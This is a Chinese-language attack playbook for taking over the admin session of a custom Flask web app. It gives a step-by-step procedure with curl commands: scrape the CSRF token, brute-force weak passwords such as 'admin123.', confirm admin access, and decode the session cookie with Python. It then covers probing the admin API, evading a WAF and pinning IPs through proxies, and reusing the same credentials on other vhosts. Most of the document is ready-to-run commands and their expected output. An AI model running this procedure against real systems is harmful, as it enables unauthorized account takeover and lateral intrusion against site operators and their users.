# Flask 自研会员/管理应用：/login 弱口令 → 管理员会话接管（可复用 SOP）

> 适用：Flask + 服务端渲染登录表单（隐藏域 csrf_token）+ Flask signed session cookie + SPA 后台的自研系统。
> 本条目所有判据来自一次实测（见 verified_note），替换 <TARGET> 即可复用。

## 0. 前置条件
1. 目标可达，且必须**用域名 + Host** 命中 vhost（裸 IP 常落到默认站）。
2. 登录页无图形验证码、无锁定（本目标同账号多次失败无封禁表现）。
3. 已知/猜到管理员账号名为 admin（本目标失败文案统一，不做账号枚举）。

## 1. 指纹
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -A "$UA" -c cj.txt -b cj.txt -D login.hdr -o login.html "http://<TARGET>/login"
# 期望：HTTP 200，Set-Cookie: session=...；HTML 内含
#   <input id="csrf_token" name="csrf_token" type="hidden" value="<TOKEN>">
CSRF=$(grep -o 'name="csrf_token"[^>]*value="[^"]*"' login.html | sed 's/.*value="//;s/"$//')
echo "CSRF=$CSRF"
```

Flask session cookie 形态（便于识别）：
```
session=<base64url(payload)>.<timestamp>.<signature>
payload 解压后 = {"_permanent":true,"csrf_token":"...","user_id":1}
```

## 2. 提交口令
```bash
curl -sS -i -A "$UA" -c cj.txt -b cj.txt -X POST "http://<TARGET>/login" \
  --data-urlencode "username=admin" \
  --data-urlencode "password=admin123." \
  --data-urlencode "csrf_token=$CSRF"
```

成功：
```
HTTP/1.1 302 Found
Location: /login?next=/admin...
Set-Cookie: session=eyJfcGVybWFuZW50Ijp0cnVlLCJjc3JmX3Rva2VuIjoi...
```

失败：
```
HTTP/1.1 200 OK
... 账号或密码错误。            ← 口令错
... <form ... csrf_token ...>   ← CSRF 失效（未带同一会话 cookie）
```

## 3. 验证后台权限（关键对照）
```bash
curl -sS -A "$UA" -b cj.txt -o admin.html -w '%{http_code} %{size_download}\n' "http://<TARGET>/admin"
# 期望 200 + SPA：<title>...</title> + <script type="module" src="/static/app/assets/index-<hash>.js">

curl -sS -o /dev/null -w '%{http_code} %{redirect_url}\n' "http://<TARGET>/admin"
# 期望 302 -> http://<TARGET>/login?next=/admin
```
两者分叉（带 cookie 200 / 不带 cookie 302）才说明会话真的生效，可排除"302 是 CSRF 失败重定向"的误判。

## 4. 解 session 确认身份
```python
import base64, json, zlib

s = open('cj.txt', encoding='utf-8').read()
tok = [l.split('\t')[-1].strip() for l in s.splitlines() if 'session' in l][-1]
p = tok.split('.')[0]
raw = base64.urlsafe_b64decode(p + '=' * (-len(p) % 4))
if raw[:1] == b'.':          # Flask 对较大 payload 会 zlib 压缩，前缀为 '.'
    raw = zlib.decompress(raw[1:])
print(json.loads(raw))
# {"_permanent": true, "csrf_token": "...", "user_id": 1}
```

## 5. 后台 API 的 CSRF 载体（拿下后台后的下一步）
- 受保护接口（例：`POST /api/generate`）需要 **会话 + CSRF** 同时具备。
- CSRF 载体实测为 JSON body 的 `csrf_token` 字段，或请求头 `X-CSRFToken` / `X-CSRF-Token`。
- 空 body `{}` → `400 请求参数格式无效。` = **已过 CSRF 校验**，只差业务参数 schema。
- schema 还原：抓 `/static/app/assets/index-*.js`（SPA 主 bundle），grep 接口路径附近的字段名/对象字面量；或从前端表单提交逻辑反推。

## 6. 失败排查表
| 现象 | 原因 | 处置 |
|---|---|---|
| 200 + 登录表单，无 302 | CSRF token 与 session 不配套 / token 过期 | 用同一 cookie jar 重新 GET /login 再取 token，一次一用 |
| 200 + 「账号或密码错误。」 | 口令错 | 注意尾点：`admin123.`；再试 `admin123`/`admin888`/`123456` 等 |
| 302 但 Location 指回登录页且无 next=/admin | 多半是 CSRF 失败重定向 | 必须做第 3 步 200/302 对照，不要只看状态码 |
| 首页 404/默认站 | 未带 Host 或 SNI 错 | 用域名访问，或 `--resolve <host>:80:<IP>` / 代理 socks5h |
| 403 / 伪造 200 空页 | 前置 WAF 要求浏览器 UA | 固定 Chrome UA，必要时补 Accept-Language / Referer |
| 连接串到非目标 IP | socks5h 远端解析结果漂移 | 改用 socks5 + --resolve 钉死源站 |

## 7. 横向提示
同族/同运营方站点常复用同一套账号口令：一个 vhost 命中 `admin / admin123.` 后，对其他 vhost 的同类 `/login` 直接复测同一口令（本任务同 IP 下存在多个不同技术栈的 vhost，口令族相同）。